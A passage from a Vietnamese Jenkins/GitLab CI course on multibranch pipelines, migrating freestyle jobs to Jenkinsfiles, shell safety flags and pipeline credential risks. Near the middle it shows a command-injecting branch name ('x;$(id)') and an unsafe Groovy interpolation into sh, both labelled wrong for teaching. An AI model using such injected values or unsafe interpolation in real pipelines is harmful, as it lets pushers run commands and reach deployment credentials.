<p>Đọc kỹ dòng của <code>release/1.0</code>: chỉ có Test, vì Jenkinsfile của nhánh đó cũ hơn, trong tệp không có stage Deploy. Còn <code>feature/dat-phong</code> có stage Deploy trong tệp mà output không liệt kê, là do chính script mô phỏng lọc theo tên: mô phỏng <strong>GIẢ ĐỊNH</strong> Deploy được bọc <code>when { branch 'main' }</code>; các Jenkinsfile mẫu do script sinh ra <em>không</em> viết dòng đó. Trên Jenkins thật, tệp không có <code>when</code> thì Deploy chạy ở mọi nhánh. Điều kiện <code>when { branch 'main' }</code> dựa vào <code>BRANCH_NAME</code>, nên nó dành cho multibranch; bước 3 dưới đây viết nó ra thật.</p>
<p>Với pull request/merge request, bạn cần thêm plugin nguồn nhánh (GitHub Branch Source, GitLab Branch Source, Bitbucket…); khi đó có thêm biến <code>CHANGE_ID</code> (số của yêu cầu gộp). Webhook, phát hiện PR và lọc nhánh học kỹ ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-4-trigger">bài 2.4</a>.</p>

<h3>Chạy thử từng bước 3: Multibranch trên Jenkins của lab</h3>
<p>Cần lab dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>: project GitLab <code>labflow</code>, agent có label <code>linux</code>, credential <code>gitlab-labflow-read</code>. Tạo nhánh mới và thay Jenkinsfile bằng tệp này:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    disableConcurrentBuilds()
  }
  stages {
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh'
      }
    }
    stage('Deploy (gia)') {
      when { branch 'main' }
      steps {
        echo "chi chay o nhanh &#36;{env.BRANCH_NAME}"
      }
    }
  }
}</code></pre>
<pre><code class="language-bash">cd labflow
git switch -c thu-multibranch
# dán nội dung ở trên vào Jenkinsfile rồi:
git add Jenkinsfile
git commit -m "ci: them stage Deploy gia chi cho main"
git push -u origin thu-multibranch</code></pre>
<p>Trên Jenkins: <strong>New Item</strong> → tên <code>labflow-nhanh</code> → <strong>Multibranch Pipeline</strong> → <strong>Branch Sources → Add source → Git</strong> → Project Repository là URL repo, Credentials chọn <code>gitlab-labflow-read</code> → Build Configuration "by Jenkinsfile", Script Path <code>Jenkinsfile</code> → Save.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> sau Save, Jenkins quét repo và liệt kê một job cho <code>main</code> và một job cho <code>thu-multibranch</code>. Trong job <code>thu-multibranch</code>, stage "Deploy (gia)" được đánh dấu bỏ qua vì điều kiện <code>when</code>. Job <code>main</code> vẫn chạy Jenkinsfile cũ (chưa có stage đó) cho tới khi bạn gộp. Push nhánh mới nữa thì bấm <strong>Scan Multibranch Pipeline Now</strong> (quét ngay), vì GitLab.com không gọi được webhook vào <code>localhost</code>. <strong>Đạt khi:</strong> bạn thấy hai job con, và log quét có nhắc tên hai nhánh.</p></div>
<p>Dòng <code>echo</code> dùng nháy kép để Groovy thay <code>env.BRANCH_NAME</code> vào chuỗi. Ở đây an toàn <em>chỉ vì</em> <code>echo</code> là bước của Jenkins, chuỗi được in ra chứ không đi qua shell. Đừng mang cách viết này sang <code>sh</code>: tên nhánh do người đẩy đặt, và Git chấp nhận cả tên như <code>x;&#36;(id)</code>. Nội suy nó vào lệnh <code>sh</code> là chèn lệnh (command injection). Trong <code>sh</code>, dùng nháy đơn để Groovy không đụng tới, và để shell đọc biến môi trường trong nháy kép:</p>
<pre><code class="language-text">// SAI: Groovy dán tên nhánh vào mã shell, rồi shell chạy nó
sh "echo &#36;{env.BRANCH_NAME}"
// ĐÚNG: shell nhận biến môi trường như một chuỗi dữ liệu
sh 'echo "$BRANCH_NAME"'</code></pre>
<p>Bí mật cũng không được nội suy kiểu nháy kép, học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">bài 4.3</a>.</p>

<h3>Góc kẻ xấu: Jenkinsfile là mã, ai sửa được nó là ra lệnh được cho agent</h3>
<p>Mặt trái của pipeline as code: người đẩy được một nhánh có thể viết bất kỳ lệnh nào vào Jenkinsfile, và multibranch sẽ chạy nó. Nếu job đó dùng được credential deploy, lệnh ấy cũng dùng được. Tài liệu Jenkins viết thẳng: đừng cho pipeline không đáng tin dùng credential đáng tin. Che chữ trong log cũng không ngăn được người cố ý lấy giá trị bằng đường khác.</p>
<p>Chuyện tương tự đã xảy ra ở nền khác: theo blog chính thức của PyPI (11/12/2024), kẻ tấn công chiếm workflow GitHub Actions của dự án Ultralytics rồi tới token PyPI, và các bản 8.3.41, 8.3.42, 8.3.45, 8.3.46 bị ảnh hưởng. Đó không phải lỗ hổng của PyPI. Bài học chung: <em>tệp CI là bề mặt tấn công</em>.</p>
<div class="callout danger"><p><strong>Cách phòng ở mức bài này:</strong> hiểu đúng folder (thư mục chứa job). Một Multibranch tự nó <em>là</em> một folder: mọi job nhánh bên trong, <code>main</code> cũng như nhánh lạ, đều dùng được credential của folder đó và của các folder cha (credential đặt ở cấp toàn Jenkins phạm vi Global cũng vậy). Folder tách được đội hoặc dự án, <strong>không tách được nhánh</strong>. Vì thế:</p>
<ul>
<li>Credential production đặt ở một <strong>job deploy riêng, trong folder khác</strong>, không phải folder cha của Multibranch.</li>
<li>Jenkinsfile của job deploy nằm ở nơi người đẩy nhánh không sửa được, ví dụ một repo riêng chỉ vài người được ghi.</li>
<li>Hạn chế ai được kích job đó. Nhớ tính cả đường <code>build job:</code> từ pipeline khác: mặc định build chạy với quyền hệ thống nội bộ, nên cần cấu hình quyền cho build (ví dụ plugin Authorize Project).</li>
<li><strong>Kiểm quyền trên job giả, không thử trực tiếp trên job production</strong> (nếu quyền cấu hình sai, lần thử sẽ deploy production thật). Tạo một job giả chỉ <code>echo</code>, không có credential thật, đặt cùng folder và cùng cấu hình quyền với job deploy. Từ một nhánh thử, gọi <code>build job:</code> vào job giả đó và phải thấy <strong>bị từ chối</strong>. Lưu ý: khi thiếu quyền, log có thể chỉ báo <code>No item named … found</code>, giống hệt lỗi gõ sai tên. Để chắc tên đúng, gọi đúng đường dẫn đó từ một job hoặc tài khoản được phép (phải chạy được), rồi mới gọi từ nhánh thử (phải bị từ chối). Nếu job giả chạy được, quyền đang hở.</li>
<li>Bảo vệ nhánh chính và bắt duyệt thay đổi tệp CI; với PR từ fork (bản sao repo của người ngoài), xem kỹ thiết lập tin cậy của plugin nguồn nhánh trước khi bật.</li>
<li><code>when { branch 'main' }</code> <em>không</em> phải hàng rào bảo mật, vì người viết nhánh xoá được dòng đó.</li>
</ul>
<p>Học tiếp ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">bài 3.3</a>.</p></div>

<h3>Khi gặp hệ thống cũ toàn freestyle</h3>
<p>Đừng viết lại tất cả trong một cuối tuần. Job cũ đang làm việc thật, kể cả những việc không ai nhớ. Đi từng job:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Kê danh sách và sao lưu</div><div class="lz-nsub">Loại job, ai gọi, đụng máy nào, lần chạy gần nhất (xem bài 1.3).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Chọn job an toàn trước</div><div class="lz-nsub">Test, lint trước; deploy production sau cùng.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chuyển lệnh vào repo</div><div class="lz-nsub">Đưa nội dung ô shell thành <code>ci/*.sh</code>, đầu mỗi tệp có <code>#!/usr/bin/env bash</code> và <code>set -euxo pipefail</code>; job cũ chỉ còn gọi script. Làm test đỏ để thấy job đỏ.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Viết Jenkinsfile gọi cùng script</div><div class="lz-nsub">Dịch từng ô: label, lịch, tham số, bước sau build.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Chạy song song, so kết quả</div><div class="lz-nsub">Job mới KHÔNG deploy thật, không tự chạy theo lịch, không gọi job khác, không gửi thông báo. So log, artifact, trạng thái.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Chuyển, rồi tắt job cũ</div><div class="lz-nsub">Disable (vô hiệu), chưa xoá. Quay lui là bật lại.</div></div></div>
</div>
<p><strong>Bước 3, đừng bỏ dòng cờ.</strong> Ô Execute shell mặc định chạy với <code>-xe</code>, nhưng một tệp script riêng mà ô đó gọi <em>không</em> thừa hưởng cờ này (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-9-bat-dau-khi-khong-co">bài 0.9</a>). Chép nguyên lệnh sang <code>ci/*.sh</code> thì <code>npm test</code> hỏng, lệnh đóng gói phía sau vẫn chạy và build XANH. Đầu <em>mọi</em> <code>ci/*.sh</code> phải là:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euxo pipefail</code></pre>
<p><code>07-co-script.sh</code> cho thấy hai trường hợp, với một <code>npm</code> giả luôn hỏng ở <code>npm test</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Ô shell chạy bằng sh -xe, nhưng tệp script nó gọi KHÔNG thừa hưởng cờ đó.
set -euo pipefail
cd "$(dirname "$0")"
rm -rf thu-co &amp;&amp; mkdir -p thu-co/bin thu-co/ci &amp;&amp; cd thu-co

# npm giả: riêng "npm test" luôn hỏng
printf '#!/bin/sh&#92;nif [ "$1" = test ]; then echo "npm test: 1 test hong"; exit 1; fi&#92;n' &gt; bin/npm
export PATH="$PWD/bin:$PATH"

lenh='npm ci
npm test
echo "tar: van dong goi"'
printf '#!/usr/bin/env bash&#92;n%s&#92;n' "$lenh" &gt; ci/thieu-co.sh
printf '#!/usr/bin/env bash&#92;nset -euxo pipefail&#92;n%s&#92;n' "$lenh" &gt; ci/du-co.sh
chmod +x bin/npm ci/*.sh

for f in thieu-co du-co; do
  echo "== o shell (sh -xe) goi ./ci/$f.sh =="
  ma=0; sh -xe -c "./ci/$f.sh" 2&gt;&amp;1 || ma=$?
  echo "ma thoat job nhan duoc: $ma"
done</code></pre>
<div class="out">== o shell (sh -xe) goi ./ci/thieu-co.sh ==
+ ./ci/thieu-co.sh
npm test: 1 test hong
tar: van dong goi
ma thoat job nhan duoc: 0
== o shell (sh -xe) goi ./ci/du-co.sh ==
+ ./ci/du-co.sh
+ npm ci
+ npm test
npm test: 1 test hong
ma thoat job nhan duoc: 1</div>
<p>Tệp thiếu cờ: test hỏng, dòng "tar: van dong goi" (tar: vẫn đóng gói) vẫn in, job nhận mã 0. Tệp đủ cờ: dừng ngay ở <code>npm test</code>, mã 1. Ba điều cần nhớ:</p>
<ul>
<li>Gọi bằng <code>./ci/test.sh</code> (tệp phải có quyền thực thi) hoặc <code>bash ci/test.sh</code>. Gọi <code>sh ci/test.sh</code> thì dòng shebang bị bỏ qua, và <code>sh</code> trên một số hệ không hiểu <code>pipefail</code>.</li>
<li>Bộ cờ này <strong>chặt hơn hành vi cũ</strong>: <code>-xe</code> của ô shell không có <code>pipefail</code> và không có <code>-u</code>. Một ống lệnh như <code>lenh-hong | tee log.txt</code> trước đây xanh, giờ đỏ; biến chưa đặt trước đây là chuỗi rỗng, giờ làm script dừng. Nếu job đổi màu sau khi chuyển, đọc log, quyết định có chủ ý rồi ghi vào merge request, đừng lặng lẽ bỏ cờ.</li>
<li>Trước khi tin job, cố ý làm một test đỏ trên nhánh thử, cho job đọc nhánh đó, và thấy job <strong>đỏ</strong>. (<code>-x</code> in lệnh ra log, cẩn thận với bí mật.)</li>
</ul>
<p><strong>Bước 5, tắt tác dụng phụ trước khi chạy song song.</strong> Bản nháp sinh ở "Chạy thử từng bước 4" bên dưới vẫn có <code>cron('H 2 * * *')</code> và <code>build job: 'labflow-smoke-staging'</code>. Chạy nguyên trạng cạnh job cũ là job thật bị kích hai lần. Trong lúc so, comment hai chỗ đó và mọi bước thông báo, deploy (kể cả lệnh nằm trong script). Comment cả khối <code>triggers</code>, đừng để khối rỗng:</p>
<pre><code class="language-text">  // tạm tắt trong lúc chạy song song
  // triggers {
  //   cron('H 2 * * *')
  // }
  ...
  post {
    success {
      archiveArtifacts artifacts: '*.tgz'
      // build job: 'labflow-smoke-staging', wait: false   // tạm tắt
    }
  }</code></pre>
<p>Chỉ bật lại khi đã tắt job cũ (bước 6). Sau khi bỏ comment, chạy tay thêm một lần để lịch được đăng ký, rồi mở cấu hình job kiểm lịch (lý do ở "Bẫy đăng ký" bên dưới). Lượt chạy tay này đã có tác dụng phụ <em>thật</em> (ở đây là gọi job smoke staging), nên chọn lúc chạy cho phù hợp.</p>
<p>Bước 5 chính là "đóng đinh hành vi" khi sửa mã cũ: ghi lại nó đang làm gì rồi mới đổi, như <a href="/courses/doc-code-cu-va-refactor/learn?lessonSlug=lgc-3-1-characterization">Legacy Code 3.1 — Characterization test</a>.</p>
<p>Bảng dịch những ô hay gặp:</p>
<table>
<thead><tr><th>Ô của freestyle</th><th>Trong Jenkinsfile declarative</th></tr></thead>
<tbody>
<tr><td>Restrict where this project can be run</td><td><code>agent { label '…' }</code></td></tr>
<tr><td>Build periodically / Poll SCM</td><td><code>triggers { cron('…') }</code> / <code>triggers { pollSCM('…') }</code></td></tr>
<tr><td>This project is parameterized</td><td><code>parameters { string(…) }</code></td></tr>
<tr><td>Execute shell</td><td><code>sh '…'</code></td></tr>
<tr><td>Archive the artifacts</td><td><code>post { … archiveArtifacts }</code></td></tr>
<tr><td>Publish JUnit test result report</td><td><code>post { always { junit '…' } }</code></td></tr>
<tr><td>Build other projects</td><td><code>post { success { build job: '…', wait: false } }</code></td></tr>
<tr><td>Discard old builds</td><td><code>options { buildDiscarder(…) }</code></td></tr>
<tr><td>Không tick "Execute concurrent builds if necessary"</td><td><code>options { disableConcurrentBuilds() }</code></td></tr>
</tbody>
</table>
<p>Vì sao phải có <code>wait: false</code>: mặc định bước <code>build</code> <em>chờ</em> job con chạy xong, job con hỏng thì job cha hỏng theo, và nếu gọi trong stage có agent thì job cha còn giữ executor (chỗ chạy build trên agent) suốt lúc chờ. "Build other projects" của freestyle thì kích job kia rồi đi tiếp. <code>wait: false</code> giữ đúng hành vi đó; đặt trong <code>post { success { … } }</code> để chỉ kích khi job này thành công, như bản nháp ở bước 4.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — job cũ chạy tuần tự, job mới bỗng chạy chồng nhau.</strong> Freestyle mặc định không chạy hai build của cùng job cùng lúc; Pipeline mặc định cho chạy chồng. Quên <code>disableConcurrentBuilds()</code> thì hai lượt deploy có thể đua nhau. cuongthai.com từng bị đúng kiểu đua này (bằng công cụ khác): ngày 03/07/2026, hai quy trình deploy tự chạy khi push đua nhau làm feed trả lỗi 500 vì schema cơ sở dữ liệu đi sau ảnh mới.</p></div>

<h3>Chạy thử từng bước 4: từ config.xml ra bản nháp Jenkinsfile</h3>
<p>Tệp <code>config-cu.xml</code> dưới đây do bài <em>viết tay và rút gọn</em> để tập, không phải bản xuất từ Jenkins thật. Thẻ <code>com.example.chat.ChatNotifier</code> là plugin bịa ra, đóng vai "plugin lạ".</p>
<pre><code class="language-text">&lt;?xml version='1.1' encoding='UTF-8'?&gt;
&lt;project&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;numToKeep&gt;10&lt;/numToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
    &lt;hudson.model.ParametersDefinitionProperty&gt;
      &lt;parameterDefinitions&gt;
        &lt;hudson.model.StringParameterDefinition&gt;
          &lt;name&gt;MOI_TRUONG&lt;/name&gt;
          &lt;defaultValue&gt;staging&lt;/defaultValue&gt;
        &lt;/hudson.model.StringParameterDefinition&gt;
      &lt;/parameterDefinitions&gt;
    &lt;/hudson.model.ParametersDefinitionProperty&gt;
  &lt;/properties&gt;
  &lt;assignedNode&gt;linux&lt;/assignedNode&gt;
  &lt;triggers&gt;
    &lt;hudson.triggers.TimerTrigger&gt;
      &lt;spec&gt;H 2 * * *&lt;/spec&gt;
    &lt;/hudson.triggers.TimerTrigger&gt;
  &lt;/triggers&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;cd $WORKSPACE
npm ci
npm test
tar czf labflow-$BUILD_NUMBER.tgz src package.json&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
  &lt;publishers&gt;
    &lt;hudson.tasks.ArtifactArchiver&gt;
      &lt;artifacts&gt;*.tgz&lt;/artifacts&gt;
      &lt;onlyIfSuccessful&gt;true&lt;/onlyIfSuccessful&gt;
    &lt;/hudson.tasks.ArtifactArchiver&gt;
    &lt;hudson.tasks.BuildTrigger&gt;
      &lt;childProjects&gt;labflow-smoke-staging&lt;/childProjects&gt;
    &lt;/hudson.tasks.BuildTrigger&gt;
    &lt;com.example.chat.ChatNotifier&gt;
      &lt;room&gt;doi-web&lt;/room&gt;
    &lt;/com.example.chat.ChatNotifier&gt;
  &lt;/publishers&gt;
&lt;/project&gt;</code></pre>
<p><code>05-nhap-jenkinsfile.mjs</code> dịch phần nó biết và nói rõ phần nó không biết:</p>
<pre><code class="language-javascript">// config.xml của job freestyle -&gt; BẢN NHÁP Jenkinsfile. Chạy: node 05-nhap-jenkinsfile.mjs config-cu.xml
// Dò bằng mẫu chữ cho tệp mẫu này; KHÔNG phải công cụ chuyển đổi đầy đủ.
import fs from 'node:fs';

const xml = fs.readFileSync(process.argv[2], 'utf8');
const one = (tag) =&gt; xml.match(new RegExp(&#96;&lt;&#36;{tag}&gt;([&#92;&#92;s&#92;&#92;S]*?)&lt;/&#36;{tag}&gt;&#96;))?.[1].trim();
const section = (tag) =&gt; one(tag) ?? '';
const todo = [];

const options = [];
if (one('concurrentBuild') === 'false') options.push('disableConcurrentBuilds()');
if (one('numToKeep')) options.push(&#96;buildDiscarder(logRotator(numToKeepStr: '&#36;{one('numToKeep')}'))&#96;);

const params = [...xml.matchAll(/StringParameterDefinition&gt;&#92;s*&lt;name&gt;(.*?)&lt;&#92;/name&gt;&#92;s*&lt;defaultValue&gt;(.*?)&lt;&#92;/defaultValue&gt;/g)]
  .map((m) =&gt; &#96;string(name: '&#36;{m[1]}', defaultValue: '&#36;{m[2]}')&#96;);
const cron = section('hudson.triggers.TimerTrigger').match(/&lt;spec&gt;(.*?)&lt;&#92;/spec&gt;/)?.[1];
const shells = [...xml.matchAll(/&lt;command&gt;([&#92;s&#92;S]*?)&lt;&#92;/command&gt;/g)].map((m) =&gt; m[1]);

// các khối sau build: biết thì chuyển, không biết thì ghi TODO
const post = [];
// lấy nguyên khối (không cắt khoảng trắng) để nhận đúng thẻ con thụt 4 dấu cách
const publishers = xml.match(/&lt;publishers&gt;([&#92;s&#92;S]*?)&lt;&#92;/publishers&gt;/)?.[1] ?? '';
for (const [, name] of publishers.matchAll(/^ {4}&lt;([&#92;w.]+)&gt;/gm)) {
  if (name === 'hudson.tasks.ArtifactArchiver') post.push(&#96;archiveArtifacts artifacts: '&#36;{one('artifacts')}'&#96;);
  else if (name === 'hudson.tasks.BuildTrigger') post.push(&#96;build job: '&#36;{one('childProjects')}', wait: false&#96;);
  else todo.push(name);
}

const block = (name, lines) =&gt; (lines.length ? [&#96;  &#36;{name} {&#96;, ...lines.map((l) =&gt; &#96;    &#36;{l}&#96;), '  }'] : []);
const out = [
  'pipeline {',
  &#96;  agent { label '&#36;{one('assignedNode')}' }&#96;,
  ...block('options', options),
  ...block('parameters', params),
  ...block('triggers', cron ? [&#96;cron('&#36;{cron}')&#96;] : []),
  '  stages {',
  "    stage('Build') {",
  '      steps {',
  ...shells.flatMap((s) =&gt; ["        sh '''", ...s.split('&#92;n').map((l) =&gt; &#96;          &#36;{l}&#96;), "        '''"]),
  '      }',
  '    }',
  '  }',
  ...(post.length ? ['  post {', '    success {', ...post.map((l) =&gt; &#96;      &#36;{l}&#96;), '    }', '  }'] : []),
  '}',
];
fs.writeFileSync('Jenkinsfile.nhap', out.join('&#92;n') + '&#92;n');
fs.writeFileSync('buoc-cu.sh', '#!/usr/bin/env bash&#92;n' + shells.join('&#92;n') + '&#92;n');
console.log(out.join('&#92;n'));
console.log(&#96;&#92;nCHƯA CHUYỂN (người phải làm): &#36;{todo.join(', ') || 'không có'}&#96;);</code></pre>
<p>Chạy <code>node 05-nhap-jenkinsfile.mjs config-cu.xml</code>:</p>
<div class="out">pipeline {
  agent { label 'linux' }
  options {
    disableConcurrentBuilds()
    buildDiscarder(logRotator(numToKeepStr: '10'))
  }
  parameters {
    string(name: 'MOI_TRUONG', defaultValue: 'staging')
  }
  triggers {
    cron('H 2 * * *')
  }
  stages {
    stage('Build') {
      steps {
        sh '''
          cd $WORKSPACE
          npm ci
          npm test
          tar czf labflow-$BUILD_NUMBER.tgz src package.json
        '''
      }
    }
  }
  post {
    success {
      archiveArtifacts artifacts: '*.tgz'
      build job: 'labflow-smoke-staging', wait: false
    }
  }
}

CHƯA CHUYỂN (người phải làm): com.example.chat.ChatNotifier</div>
<p>Đây là <em>bản nháp</em>, chưa được Jenkins kiểm (máy soạn không có Jenkins hay Groovy). Phải sửa tay ít nhất hai chỗ: thông báo chat còn thiếu, và tham số <code>MOI_TRUONG</code> có khai mà không lệnh nào dùng. Hỏi lại: job cũ lấy nó ở đâu, hay nó đã chết?</p>
<p><strong>Bẫy đăng ký: khai trong Jenkinsfile chưa có nghĩa là job đã có.</strong> <code>parameters</code>, <code>triggers</code> và <code>options</code> chỉ được ghi vào cấu hình job <em>khi một lượt chạy đã đọc Jenkinsfile</em>. Trước lượt đầu tiên, job mới chưa có lịch cron và chưa có nút <strong>Build with Parameters</strong>. Vì vậy phải kiểm <em>hai lần</em>, ở hai thời điểm khác nhau:</p>
<ul>
<li><strong>Lần 1, khi tác dụng phụ còn tắt (bước 5):</strong> chạy tay một lần, rồi mở cấu hình job và <em>chỉ</em> kiểm tham số và các tuỳ chọn (<code>options</code>). Lúc này job <em>không có lịch là đúng</em>, vì cả khối <code>triggers</code> đang bị comment. Đừng dựa vào giá trị tham số trong lượt đầu đó.</li>
<li><strong>Lần 2, ở bước 6:</strong> tắt job cũ, bỏ comment <code>triggers</code>, chạy tay thêm một lần, rồi mới kiểm lịch cron trong cấu hình job.</li>
</ul>
<p>Bỏ qua lần kiểm thứ hai, bạn tắt job cũ và đêm đó có thể không có gì chạy.</p>
<p>Script cũng tách riêng phần lệnh ra <code>buoc-cu.sh</code>. Cho ShellCheck (công cụ soi lỗi script shell) đọc nó: <code>shellcheck buoc-cu.sh</code>, ShellCheck 0.11.0 trên máy soạn:</p>
<div class="out">
In buoc-cu.sh line 2:
cd $WORKSPACE
^-----------^ SC2164 (warning): Use 'cd ... || exit' or 'cd ... || return' in case cd fails.
   ^--------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
cd "$WORKSPACE" || exit


In buoc-cu.sh line 5:
tar czf labflow-$BUILD_NUMBER.tgz src package.json
                ^-----------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
tar czf labflow-"$BUILD_NUMBER".tgz src package.json

For more information:
  https://www.shellcheck.net/wiki/SC2164 -- Use 'cd ... || exit' or 'cd ... |...
  https://www.shellcheck.net/wiki/SC2086 -- Double quote to prevent globbing ...
mã thoát: 1</div>
<p>Cảnh báo SC2164 đáng chú ý: nếu <code>cd</code> hỏng, các lệnh sau chạy ở nhầm thư mục. <code>buoc-cu.sh</code> mới chỉ là bản chép thô. Trong ô freestyle, <code>-e</code> làm script dừng; trong tệp riêng này cờ đó <strong>không còn</strong>. Trước khi dùng nó làm <code>ci/*.sh</code>, thêm <code>set -euxo pipefail</code> ngay sau shebang như bước 3, và đặt nháy kép cho biến.</p>
<p>Jenkins cũng có plugin <strong>Declarative Pipeline Migration Assistant</strong> (trợ lý chuyển sang declarative). Trang plugin nói nó sinh một Jenkinsfile khởi đầu theo kiểu "cố hết sức", hỗ trợ số plugin hạn chế, chỗ không hỗ trợ thì để stage giữ chỗ. Dùng để đỡ gõ, không dùng để khỏi đọc.</p>

<h3>Cái bẫy lớn nhất khi tách ô shell thành nhiều bước</h3>
<p>Jenkinsfile gọn đẹp hơn khi chia nhiều bước <code>sh</code>. Nhưng mỗi bước là một tiến trình shell mới. <code>cd</code> và <code>export</code> không sống sang bước sau. <code>04-tach-buoc.sh</code> chứng minh bằng hai tiến trình <code>sh</code> thật:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Mỗi bước sh của Pipeline là một tiến trình shell mới. Thử bằng bash thật.
set -euo pipefail
cd "$(dirname "$0")"
rm -rf thu-buoc &amp;&amp; mkdir -p thu-buoc/web &amp;&amp; cd thu-buoc
goc="$PWD"

echo '== Một ô Execute shell (một tiến trình) =='
sh -e -c 'cd web; export APP_ENV=staging; echo "o dau: &#36;{PWD#"$1"}  APP_ENV=$APP_ENV"' _ "$goc"

echo '== Tách thành hai bước sh (hai tiến trình) =='
sh -e -c 'cd web; export APP_ENV=staging'
sh -e -c 'echo "o dau: &#36;{PWD#"$1"}  APP_ENV=&#36;{APP_ENV:-&lt;mat&gt;}"' _ "$goc"</code></pre>
<div class="out">== Một ô Execute shell (một tiến trình) ==
o dau: /web  APP_ENV=staging
== Tách thành hai bước sh (hai tiến trình) ==
o dau:   APP_ENV=&lt;mat&gt;</div>
<p>Cách giữ hành vi: đơn giản nhất là để nguyên trong một khối <code>sh '''…'''</code>. Nếu muốn tách, dùng công cụ của Pipeline, và chú ý <em>đặt ở đâu</em>:</p>
<ul>
<li><code>dir('web') { … }</code> là một <strong>bước</strong>, nằm trong <code>steps</code>; nó thay cho <code>cd</code>.</li>
<li><code>environment { … }</code> là một <strong>khối khai báo</strong>, đặt ở cấp <code>pipeline</code> hoặc <code>stage</code>. Viết nó trong <code>steps</code> là lỗi cú pháp.</li>
<li>Cần biến chỉ cho vài bước ngay trong <code>steps</code> thì dùng <code>withEnv</code>.</li>
</ul>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment { APP_ENV = 'staging' }          // cấp pipeline (hoặc stage): thay cho export
  stages { stage('Build') { steps {
    dir('web') { sh 'npm test' }               // bước trong steps: thay cho cd web
    withEnv(['DEBUG=1']) { sh './ci/smoke.sh' }  // biến chỉ sống trong khối này
  } } }
}</code></pre>
<p>Chi tiết về <code>environment</code> ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">bài 2.2</a>.</p>
<p>Trước khi chạy thử Jenkinsfile mới, nhờ chính Jenkins kiểm cú pháp bằng linter (bộ soát lỗi). Cần một API token (mã truy cập thay mật khẩu) của chính bạn, đặt trong biến môi trường:</p>
<pre><code class="language-bash">curl -sS -X POST --user "$JENKINS_USER:$JENKINS_TOKEN" &#92;
  -F "jenkinsfile=&lt;Jenkinsfile.nhap" &#92;
  http://localhost:8080/pipeline-model-converter/validate</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> Jenkins trả về một câu cho biết Jenkinsfile hợp lệ, hoặc danh sách lỗi kèm số dòng. Linter chỉ soát cú pháp declarative, không biết credential, label hay job con có thật không. <strong>Đạt khi:</strong> không còn lỗi cú pháp.</p></div>
<p>Hai công cụ trên giao diện cũng đỡ phải nhớ cú pháp: <strong>Snippet Generator</strong> (<code>/pipeline-syntax</code>, điền form ra một bước) và <strong>Declarative Directive Generator</strong> (<code>/directive-generator</code>, điền form ra một khối).</p>

<h3>Nếu… thì sao?</h3>
<ul>
<li><strong>Nếu khách hàng cấm sửa job cũ?</strong> Vẫn xin được hai thứ ít rủi ro: sao lưu <code>config.xml</code> và bật lịch sử cấu hình. Rồi dựng job mới bên cạnh, không đụng job cũ.</li>
<li><strong>Nếu Jenkinsfile hỏng cú pháp trên một nhánh?</strong> Build của nhánh đó hỏng; nhánh khác vẫn dùng tệp của chúng.</li>
<li><strong>Nếu đổi tên nhánh?</strong> Với multibranch đó là một nhánh mới và một job mồ côi: số build bắt đầu lại, lịch sử cũ nằm ở job cũ cho tới khi bị dọn.</li>
<li><strong>Nếu muốn thử sửa mà chưa commit?</strong> Pipeline có nút <strong>Replay</strong> (chạy lại với mã sửa tạm). Học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-4-thong-bao-giao-dien">bài 5.4</a>. Nhớ đưa phần sửa đúng vào Git.</li>
<li><strong>Nếu chỉ cần một việc vặt chạy một lần?</strong> Freestyle vẫn làm được. Khi việc đó đụng production hoặc sống quá một tuần, đưa vào Git.</li>
</ul>

<h3>cuongthai.com: có cần Jenkinsfile không?</h3>
<p>Chưa. cuongthai.com chạy một VPS với Docker Compose; GitHub Actions lo lint và typecheck, còn deploy là script <code>deploy-nha.sh</code> chạy tay. Nhưng ý chính của bài đã áp dụng được: <em>logic deploy là một script viết ra, không phải trí nhớ của người bấm</em>. Ngày 23/09/2026 script từng đẩy <code>HEAD</code> lúc đẩy thay vì đúng commit đã deploy, làm 26 commit chưa deploy lọt lên GitHub; cách sửa là chốt mã commit (SHA) ngay lúc bắt đầu. Sửa được rõ ràng như vậy vì lỗi nằm trong chữ đọc được. Khi nào đáng thêm Jenkins/GitLab pipeline đầy đủ: khi có nhiều người cùng phát hành, cần người duyệt, cần lịch sử ai deploy gì.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
